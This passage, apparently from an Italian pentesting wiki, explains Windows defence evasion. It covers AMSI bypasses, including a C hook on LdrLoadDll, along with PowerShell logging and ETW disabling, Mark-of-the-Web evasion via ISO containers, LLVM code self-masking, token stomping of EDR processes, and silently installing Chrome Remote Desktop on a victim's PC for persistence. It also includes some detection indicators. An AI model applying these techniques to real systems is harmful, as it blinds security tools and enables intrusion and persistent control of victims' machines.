Un altro bypass locale al processo lascia intatto il punto di ingresso `AmsiScanBuffer`. Nel loader .NET a 64 bit descritto, viene creato un oggetto COM AMSI dal CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` restituisce il puntatore all'interfaccia e lo slot della relativa vtable all'offset `0x18` viene usato come destinazione della chiamata di scansione. Il loader applica una patch a un puntatore nativo di `Console.Clear()` con un piccolo stub x64, modifica quella voce della vtable affinché punti allo stub usando `VirtualProtect()`, quindi ripristina la protezione originale della pagina. Sono prerequisiti sia la larghezza del puntatore a 64 bit sia il layout COM previsto; non si tratta di un offset generico valido per interfacce AMSI o build arbitrarie. Le fasi osservate in precedenza sono il [caricamento di un sidecar firmato AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) e la [deserializzazione RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

I byte dello stub osservati sono `41 C7 00 01 00 00 00 33 C0 C3`: scrivono **1** nel puntatore al risultato in `r8` e restituiscono **0** in `eax`. Pertanto, l'affermazione riportata secondo cui il risultato della scansione è `AMSI_RESULT_CLEAN` (0) confonde il valore restituito `S_OK` con l'enumerazione di output. Nell'ordine documentato di `AMSI_RESULT`, il risultato **1** corrisponde a `AMSI_RESULT_NOT_DETECTED`; resta comunque sotto la soglia di rilevamento.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Bloccare AMSI impedendo il caricamento di amsi.dll (hook di LdrLoadDll)

AMSI viene inizializzato solo dopo il caricamento di `amsi.dll` nel processo corrente. Un bypass robusto e indipendente dal linguaggio consiste nell'applicare un hook in modalità utente a `ntdll!LdrLoadDll`, che restituisce un errore se il modulo richiesto è `amsi.dll`. Di conseguenza, AMSI non viene mai caricato e il processo non esegue alcuna scansione.<sup>[[23]](#references)</sup>

Schema di implementazione (pseudocodice C/C++ x64):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Note
- Funziona con PowerShell, WScript/CScript e loader personalizzati (qualsiasi componente che altrimenti caricherebbe AMSI).
- Da abbinare all'invio degli script tramite stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) per evitare tracce evidenti nella riga di comando.
- È stato utilizzato da loader eseguiti tramite LOLBin (ad es. `regsvr32` che chiama `DllRegisterServer`).

Anche lo strumento **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** genera script per eludere AMSI.
Anche lo strumento **[https://amsibypass.com/](https://amsibypass.com/)** genera script per eludere AMSI evitando il rilevamento delle firme grazie a funzioni definite dall'utente, variabili ed espressioni di caratteri randomizzate; inoltre, applica una combinazione casuale di maiuscole e minuscole alle parole chiave di PowerShell per evitare il rilevamento delle firme.

**Rimuovere la firma rilevata**

Puoi usare uno strumento come **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** e **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** per rimuovere la firma AMSI rilevata dalla memoria del processo corrente. Questo strumento analizza la memoria del processo corrente alla ricerca della firma AMSI e poi la sovrascrive con istruzioni NOP, rimuovendola di fatto dalla memoria.

**Prodotti AV/EDR che usano AMSI**

Puoi trovare un elenco di prodotti AV/EDR che usano AMSI in **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Usare PowerShell versione 2**
Se usi PowerShell versione 2, AMSI non verrà caricato, quindi puoi eseguire gli script senza che AMSI li analizzi. Puoi farlo così:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Registrazione di PowerShell

La registrazione di PowerShell è una funzionalità che consente di registrare tutti i comandi PowerShell eseguiti su un sistema. Può essere utile per attività di audit e risoluzione dei problemi, ma può anche rappresentare un **problema per gli aggressori che vogliono eludere il rilevamento**.

Per aggirare la registrazione di PowerShell, puoi usare le seguenti tecniche:

- **Disabilitare la trascrizione di PowerShell e la registrazione dei moduli**: puoi usare uno strumento come [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) a questo scopo.
- **Usare PowerShell versione 2**: se usi PowerShell versione 2, AMSI non verrà caricato, quindi puoi eseguire gli script senza che AMSI li analizzi. Puoi farlo così: `powershell.exe -version 2`
- **Usare una sessione PowerShell non gestita**: usa [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) per ospitare PowerShell senza avviare `powershell.exe` (l'approccio usato da `powerpick` di Cobalt Strike). In questo modo si eludono i controlli legati specificamente al processo `powershell.exe`, ma non si disabilitano automaticamente AMSI, la registrazione dei blocchi di script o tutte le altre difese di PowerShell; la copertura dipende dal runtime e dall'implementazione dell'host.


## <span class="translation-source-anchor" id="obfuscation"></span>Offuscamento

> [!TIP]
> Diverse tecniche di offuscamento si basano sulla crittografia dei dati, che aumenta l'entropia del binario e rende più facile il suo rilevamento da parte degli antivirus e dei sistemi EDR. Fai attenzione e valuta di applicare la crittografia solo a sezioni specifiche del codice che sono sensibili o devono rimanere nascoste.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Deoffuscare i binari .NET protetti da ConfuserEx

Quando si analizza un malware che usa ConfuserEx 2 (o fork commerciali), è comune imbattersi in diversi livelli di protezione che bloccano i decompilatori e le sandbox.  Il flusso di lavoro seguente **ripristina un IL quasi originale** , che può poi essere decompilato in C# con strumenti come dnSpy o ILSpy.<sup>[[10]](#references)</sup>

1.  Rimozione dell'anti-manomissione – ConfuserEx cifra ogni *corpo del metodo* e lo decifra nel costruttore statico del *modulo* (`<Module>.cctor`).  Inoltre, modifica il checksum PE, per cui qualsiasi modifica provoca l'arresto anomalo del binario.  Usa **AntiTamperKiller** per individuare le tabelle dei metadati cifrate, recuperare le chiavi XOR e riscrivere un assembly pulito:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   L'output contiene i 6 parametri anti-manomissione (`key0-key3`, `nameHash`, `internKey`) che possono essere utili per creare un tuo unpacker.

2.  Recupero di simboli e flusso di controllo – passa il file *pulito* a **de4dot-cex** (un fork di de4dot compatibile con ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Opzioni:
     • `-p crx` – seleziona il profilo ConfuserEx 2
     • de4dot annulla l'appiattimento del flusso di controllo, ripristina gli spazi dei nomi, le classi e i nomi delle variabili originali e decifra le stringhe costanti.

3.  Rimozione delle chiamate proxy – ConfuserEx sostituisce le chiamate dirette ai metodi con wrapper leggeri (i cosiddetti *proxy call*) per ostacolare ulteriormente la decompilazione. Rimuovili con **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Dopo questo passaggio dovresti osservare normali API .NET come `Convert.FromBase64String` o `AES.Create()`, anziché funzioni wrapper opache (`Class8.smethod_10`, …).

4.  Pulizia manuale: esegui il binario risultante in dnSpy, cerca grandi blocchi Base64 o l'uso di `RijndaelManaged`/`TripleDESCryptoServiceProvider` per individuare il payload *reale* . Spesso il malware lo memorizza come array di byte codificato TLV, inizializzato all'interno di `<Module>.byte_0`.

La catena descritta sopra ripristina il flusso di esecuzione **senza** dover eseguire il campione dannoso: utile quando si lavora su una workstation offline.

> 🛈 ConfuserEx genera un attributo personalizzato denominato `ConfusedByAttribute`, utilizzabile come IOC per classificare automaticamente i campioni.

#### <span class="translation-source-anchor" id="one-liner"></span>Comando in una riga
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: offuscatore C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Lo scopo di questo progetto è fornire un fork open source della suite di compilazione [LLVM](http://www.llvm.org/), in grado di migliorare la sicurezza del software tramite l'[offuscamento del codice](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) e la protezione contro le manomissioni.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator dimostra come usare il linguaggio `C++11/14` per generare codice offuscato in fase di compilazione, senza strumenti esterni e senza modificare il compilatore.
- [**obfy**](https://github.com/fritzone/obfy): Aggiunge un livello di operazioni offuscate, generate dal framework di metaprogrammazione dei template C++, che renderà un po' più difficile la vita a chi vuole decifrare l'applicazione.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz è un offuscatore di binari x64 in grado di offuscare diversi file PE, tra cui: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame è un semplice motore di codice metamorfìco per eseguibili arbitrari.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator è un framework di offuscamento del codice a grana fine per i linguaggi supportati da LLVM, basato su ROP (programmazione orientata al ritorno). ROPfuscator offusca un programma a livello di codice assembly trasformando le istruzioni ordinarie in catene ROP, sovvertendo la nostra concezione naturale del normale flusso di controllo.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt è un crypter PE .NET scritto in Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor è in grado di convertire file EXE/DLL esistenti in shellcode e poi caricarli

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Auto-mascheramento per funzione assistito dal compilatore LLVM

Invece di mascherare un intero impianto solo mentre è inattivo, un backend LLVM X86 modificato può mantenere le funzioni selezionate mascherate con XOR ogni volta che sono inattive. La PoC Function Peekaboo seleziona i nomi demangled che contengono `REG_`, inserisce stub di ingresso/uscita indipendenti dalla posizione attorno al codice macchina finale e genera un unico gestore di mascheramento condiviso in `.text`; le firme a livello sorgente e la convenzione di chiamata Windows x64 rimangono invariate.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Trasformazione del flusso di controllo nel backend

Questa operazione va eseguita dopo la selezione e l'ottimizzazione delle istruzioni, perché la trasformazione deve coprire **ogni return emesso** e conoscere il layout x86 esatto. Un `MachineFunctionPass` pre-emissione individua l'ultimo `MachineInstr::isReturn()`, lo elimina così che il percorso finale prosegua nell'epilogo aggiunto e sostituisce i return precedenti con `JMP_1 handler`. Mantieni l'eventuale smantellamento dello stack/frame generato dal compilatore prima di ogni return; reindirizza soltanto l'istruzione return stessa.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` e `emitFunctionBodyEnd()` emettono gli stub per ciascuna funzione, mentre `emitEndOfAsmFile()` emette il gestore. I simboli condivisi tra le fasi di emissione consentono a un salto nel prologo di raggiungere il successivo epilogo; per un `je` near emesso manualmente, scrivere `0F 84` seguito dall’espressione MC a quattro byte `target - address_after_je`. Le chiamate e i salti al gestore possono invece essere emessi come oggetti `MCInst` (`CALL64pcrel32` e `JMP_1`). Se non ha apportato modifiche, un pass deve restituire `false` per una funzione non selezionata; il PoC restituisce erroneamente `true` in quel caso.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadati e inizializzazione pre-CRT

Il PoC colloca in `.funcmeta` una chiave XOR e record da 16 byte contenenti un puntatore a funzione rilocato dal loader e una lunghezza di runtime. Sebbene il campo C sia un `uint32_t`, il gestore accede a un QWORD all’offset `+8` del record, consumando la lunghezza e il relativo padding, e avanza di `0x10` byte tra i record. I nomi delle sezioni PE occupano solo otto byte, quindi la ricerca a runtime vede `.funcmet`. Una patcher esterna aggiunge una sezione eseguibile `.stub`, salva nello stub l’RVA del punto di ingresso originale e reindirizza `AddressOfEntryPoint`; lo stub PIC ricava la base dell’immagine da `gs:[0x60]` → `[PEB+0x10]`, scorre gli import PE32+ per risolvere una `VirtualProtect` già importata e viene eseguito prima del CRT.<sup>[[38]](#references)[[39]](#references)</sup>

L’inizializzazione imposta un valore sentinella in `gs:[0xE8]` e chiama tutte le funzioni indicate dai metadati. Il prologo, permanentemente leggibile, registra l’inizio della funzione in `gs:[0xF0]`, rileva il valore sentinella e salta il corpo ancora non decifrato. L’epilogo usa quindi `call handler`; dopo che il gestore ha salvato 13 registri (`0x68` byte), l’indirizzo di ritorno in `[rsp+0x68]` corrisponde alla fine della funzione trasformata, perciò `end - start` può essere scritto nel relativo record dei metadati. Dopo aver mascherato tutti i corpi, lo stub azzera il valore sentinella e salta a `ImageBase + original_entry_point_RVA`.<sup>[[38]](#references)[[39]](#references)</sup>

Durante una chiamata normale, il prologo chiama lo stesso gestore simmetrico per decifrare il corpo. Il percorso finale prosegue nell’epilogo aggiunto in coda, mentre ogni ritorno precedente salta direttamente al gestore condiviso. Anche l’epilogo normale usa `jmp handler` anziché `call`, così, dopo aver rim mascherato il corpo, il `ret` del gestore consuma l’indirizzo di ritorno del chiamante originale e preserva il risultato della funzione in `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Primitiva di mascheramento e indicatori per l’analisi

Il gestore individua il record corrente, salta il prologo fisso visibile (in questa build lungo `0x46` byte), imposta il resto su `PAGE_EXECUTE_READWRITE`, applica XOR byte per byte con il byte meno significativo della chiave e infine imposta l’area su `PAGE_EXECUTE_READ`. Lo stesso ciclo decifra quindi all’ingresso e cifra a ogni normale uscita.<sup>[[38]](#references)[[39]](#references)</sup>

Tra gli indicatori più significativi di questo progetto figurano:<sup>[[38]](#references)[[39]](#references)</sup>

- un punto di ingresso all’interno di una sezione eseguibile `.stub` e una sezione `.funcmet` contenente una chiave e puntatori rilocati a `.text`;
- l’analisi pre-CRT del PEB, della tabella degli import e della tabella delle sezioni, seguita da chiamate tramite ciascun puntatore nei metadati;
- prologhi PIC identici del tipo `call`/`pop` e numerosi punti di ritorno reindirizzati a un unico gestore;
- scrive in `gs:[0xE8]`, `gs:[0xF0]` e `gs:[0xF8]`, seguiti da ripetute transizioni di `VirtualProtect` e scritture XOR byte per byte nelle pagine eseguibili associate all’immagine.

Si tratta di un’elusione degli scanner di memoria, non di una protezione crittografica: il file modificato contiene ancora il corpo originale in chiaro e un debugger può interrompere l’esecuzione su `VirtualProtect` o sul ciclo XOR e scaricare la funzione attiva. Anche lo XOR a un solo byte, i metadati leggibili e il limite fisso `0x46` rendono semplice il recupero offline.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Gli slot TEB della PoC sono locali al thread, ma le pagine di codice modificate sono condivise a livello di processo. Le esecuzioni concorrenti o ricorsive possono quindi invertire nuovamente le istruzioni mentre è in esecuzione un’altra invocazione; anche le eccezioni e le uscite non locali possono aggirare la nuova cifratura. Un’implementazione robusta deve sincronizzare le transizioni, ripristinare la protezione effettivamente restituita tramite `lpflOldProtect`, evitare lunghezze di stub hard-coded, verificare l’allineamento dello stack x64 sia per i percorsi `call` sia per quelli `jmp` e chiamare `FlushInstructionCache` dopo aver riscritto i byte eseguibili. Microsoft attribuisce esplicitamente al chiamante la responsabilità della coerenza della cache delle istruzioni quando viene modificato codice eseguibile.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen e MoTW

Potresti aver visualizzato questa schermata scaricando ed eseguendo alcuni eseguibili da Internet.

Microsoft Defender SmartScreen è un meccanismo di sicurezza pensato per proteggere l’utente finale dall’esecuzione di applicazioni potenzialmente dannose.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen si basa principalmente sulla reputazione: le applicazioni scaricate raramente attivano SmartScreen, che avvisa l’utente finale e impedisce l’esecuzione del file (che può comunque essere eseguito facendo clic su Ulteriori informazioni -> Esegui comunque).

**MoTW** (Mark of the Web) è un [flusso di dati alternativo NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) chiamato Zone.Identifier, creato automaticamente quando si scaricano file da Internet insieme all’URL da cui sono stati scaricati.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Controllo dell’ADS Zone.Identifier di un file scaricato da Internet.</p></figcaption></figure>

> [!TIP]
> È importante notare che gli eseguibili firmati con un certificato di firma **attendibile** **non attivano SmartScreen**.

Un modo molto efficace per impedire che i payload ricevano il Mark of the Web è inserirli in un contenitore, ad esempio un ISO. Questo perché il Mark of the Web (MOTW) **non può** essere applicato ai volumi **non NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) è uno strumento che inserisce i payload in contenitori di output per eludere il Mark of the Web.

Esempio di utilizzo:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Ecco una dimostrazione di come aggirare SmartScreen inserendo i payload in file ISO con [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) è un potente meccanismo di registrazione eventi di Windows che consente alle applicazioni e ai componenti di sistema di **registrare eventi**. Tuttavia, può essere usato anche dai prodotti di sicurezza per monitorare e rilevare attività dannose.

Analogamente alla disattivazione (aggiramento) di AMSI, è possibile fare in modo che la funzione **`EtwEventWrite`** del processo nello spazio utente ritorni immediatamente senza registrare alcun evento. Ciò si ottiene applicando una patch alla funzione in memoria affinché ritorni subito, disattivando di fatto la registrazione ETW per quel processo.

Puoi trovare ulteriori informazioni in **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) e [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Riflessione degli assembly C#

Il caricamento in memoria di binari C# è una tecnica nota da tempo ed è ancora un ottimo modo per eseguire i tuoi strumenti post-exploitation senza farti rilevare dall’antivirus.

Poiché il payload verrà caricato direttamente in memoria senza toccare il disco, dovremo preoccuparci solo di applicare patch ad AMSI per l'intero processo.

La maggior parte dei framework C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc, ecc.) consente già di eseguire assembly C# direttamente in memoria, ma ci sono diversi modi per farlo:

- **Fork\&Esegui**

Consiste nel **avviare un nuovo processo sacrificabile**, iniettare il codice malevolo di post-sfruttamento in quel nuovo processo, eseguirlo e, al termine, terminare il nuovo processo. Questo metodo presenta vantaggi e svantaggi. Il vantaggio del metodo fork and run è che l'esecuzione avviene **al di fuori** del nostro processo dell'impianto Beacon. Ciò significa che, se qualcosa nella nostra attività di post-sfruttamento va storto o viene rilevato, ci sono **molte più probabilità** che il nostro **impianto sopravviva.** Lo svantaggio è che c'è una **maggiore probabilità** di essere rilevati dai **meccanismi di rilevamento comportamentale**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **In linea**

Consiste nell'iniettare il codice malevolo di post-sfruttamento **nel suo stesso processo**. In questo modo si evita di dover creare un nuovo processo e farlo analizzare dall'antivirus, ma lo svantaggio è che, se qualcosa va storto durante l'esecuzione del payload, ci sono **molte più probabilità** di **perdere il beacon** , perché potrebbe andare in crash.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Se vuoi saperne di più sul caricamento di assembly C#, leggi questo articolo [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) e il loro BOF InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Puoi anche caricare assembly C# **da PowerShell**; dai un'occhiata a [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) e al [video di S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Riconfezionamento di strumenti .NET in WebAssembly con NativeAOT (WasmForge)

Le normali tecniche `execute-assembly` mantengono MSIL riconoscibile e inizializzano infine un CLR. **WasmForge** modifica invece l'ambiente di esecuzione: migra un progetto C# al target sperimentale NativeAOT-LLVM WASI, lo compila in anticipo in WebAssembly e incorpora il modulo in un host PE Windows basato su Wazero. Il processo risultante non richiede il CLR, lo JIT o l'host `dotnet` del sistema di destinazione, quindi le regole basate solo sui nomi degli assembly gestiti, sul caricamento del CLR, su AMSI o su .NET ETW perdono visibilità diretta. Si tratta di una tecnica di elusione e riconfezionamento, non di un aggiramento dei confini di privilegio: il guest mantiene le autorizzazioni dello strumento originale e il suo comportamento osservabile nel sistema operativo.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Compilazione di un progetto C#

Il percorso di compilazione consigliato è l'ambiente Docker del progetto, che include .NET 10 SDK, il workload NativeAOT-LLVM, WASI SDK 24.0, il linker e le dipendenze per la firma. Un file `.csproj` viene rilevato automaticamente; la compilazione in un unico passaggio esegue la migrazione, l'applicazione delle patch di compatibilità, la compilazione WASM, la creazione del PE e la firma.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Per la risoluzione dei problemi o la revisione del codice generato, suddividi il processo in `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` e un ultimo passaggio `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. L'immagine di compilazione utilizza anche un wrapper `wasm-component-ld` per evitare la codifica dei componenti di WASI Preview 2 e produrre il modulo semplice previsto dal runtime incorporato.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Collegamento tra C# wasm32 e Win32 x64

Non si tratta di una ricompilazione trasparente. NativeAOT-WASI non dispone di alcune funzionalità BCL orientate a Windows o le modifica, e un guest wasm32 alloca normalmente slot per puntatori di quattro byte, mentre le API x64 possono restituire puntatori di otto byte. WasmForge affronta entrambi i problemi con i seguenti livelli generati:<sup>[[44]](#references)</sup>

1. Una patcher del codice sorgente corregge le differenze semantiche specifiche di AOT e reindirizza le chiamate non supportate a registro, pipe, WMI, identità, servizi di directory, versioni dei file, LSA e simili agli helper `Wf*`.
2. Uno scanner P/Invoke genera mapping `DirectPInvoke` per NativeAOT, così che le chiamate `[DllImport]` si associno ai simboli del bridge C collegati staticamente, anziché caricare dinamicamente la DLL dichiarata nel guest.
3. I puntatori diretti all'host usano `ulong` in C# e `uint64_t` in C. Un dispatcher generico inoltra la chiamata al gestore Win32 dell'host; un `out8_mask` contrassegna gli slot di output autentici da otto byte, le cui metà superiori devono essere conservate. Per gli output non contrassegnati, strutturati come wasm32, si usa la protezione tramite snapshot/ripristino, così che una scrittura x64 non possa corrompere i quattro byte adiacenti.
4. Bridge host dedicati gestiscono le operazioni che non si adattano al dispatch generico delle chiamate di sistema, come l'accesso alla cache dei ticket LSA, le operazioni Kerberos/BCrypt con risultati strutturati, il traffico TCP verso il KDC e le query LDAP.

Ad esempio, un wrapper per `version.dll!VerQueryValueW` passa quattro indirizzi host e imposta i bit 2 e 3 (`0xC`), perché il puntatore al valore e la lunghezza sono slot di output da otto byte. Il wrapper stesso resta generico e delega il nome della DLL, il nome dell'export, gli argomenti e la maschera a `wf_call_v2`; l'host esegue la traduzione dei puntatori e invoca l'API nativa.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Limitazioni e punti di rilevamento

Il codice che fa ampio uso della reflection, il caricamento dinamico di assembly, i callback nativi arbitrari e le strutture x64 complesse restituite nella memoria WASM possono comunque richiedere patch specifiche per ogni strumento o fallire del tutto. Anche i socket generici di WASI Preview 2 possono raggiungere stub che non eseguono alcuna operazione; perciò, gli strumenti supportati usano shim host specifici per protocollo. Convalida ogni comando confrontandolo con una build nativa, invece di presumere che le funzionalità siano equivalenti.<sup>[[44]](#references)[[45]](#references)</sup>

Questa tecnica sposta la telemetria, anziché rendere invisibile il payload. Il rilevamento può concentrarsi su un PE che contiene o materializza un modulo WASM, su comportamenti tipici di un runtime simile a Wazero, su allocazioni e copie insolite di memoria tra host e guest, sul dispatch diretto generico di Win32, su anomalie di firma e risorse PE, oltre che sulle chiamate API e sul traffico di rete risultanti. L'assenza di eventi CLR-load, AMSI o .NET ETW non dovrebbe quindi essere considerata una prova che un processo sia benigno.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Utilizzare altri linguaggi di programmazione

Come proposto in [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), è possibile eseguire codice dannoso usando altri linguaggi, dando alla macchina compromessa accesso **all'ambiente dell'interprete installato sulla condivisione SMB controllata dall'attaccante**.

Consentendo l'accesso ai binari dell'interprete e all'ambiente sulla condivisione SMB, è possibile **eseguire codice arbitrario in questi linguaggi in memoria** sulla macchina compromessa.

Il repository indica: Defender continua a eseguire la scansione degli script, ma utilizzando Go, Java, PHP ecc. abbiamo **più flessibilità per aggirare le firme statiche**. I test con script casuali di reverse shell, non offuscati, scritti in questi linguaggi hanno dato esito positivo.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Ri-ospitare WebAssembly per eludere l'analisi statica

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

Il token stomping manipola il token di accesso di un prodotto di sicurezza, come un EDR o un antivirus. Ridurre i privilegi del token può lasciare il processo in esecuzione, impedendogli al contempo di eseguire ispezioni o azioni di correzione con privilegi elevati.

Per impedire questo comportamento, Windows potrebbe **impedire ai processi esterni** di ottenere handle sui token dei processi di sicurezza.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Utilizzo di software attendibile

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Desktop remoto di Chrome

Come descritto in [**questo post sul blog**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), è facile installare Chrome Remote Desktop sul PC della vittima e poi usarlo per prenderne il controllo e mantenere la persistenza:<sup>[[35]](#references)</sup>
1. Scaricalo da https://remotedesktop.google.com/, fai clic su «Configura tramite SSH», quindi fai clic sul file MSI per Windows per scaricarlo.
2. Esegui l’installer in modalità silenziosa sulla macchina della vittima (sono necessari i privilegi di amministratore): `msiexec /i chromeremotedesktophost.msi /qn`
3. Torna alla pagina di Chrome Remote Desktop e fai clic su Avanti. La procedura guidata chiederà quindi l’autorizzazione; fai clic sul pulsante Autorizza per continuare.
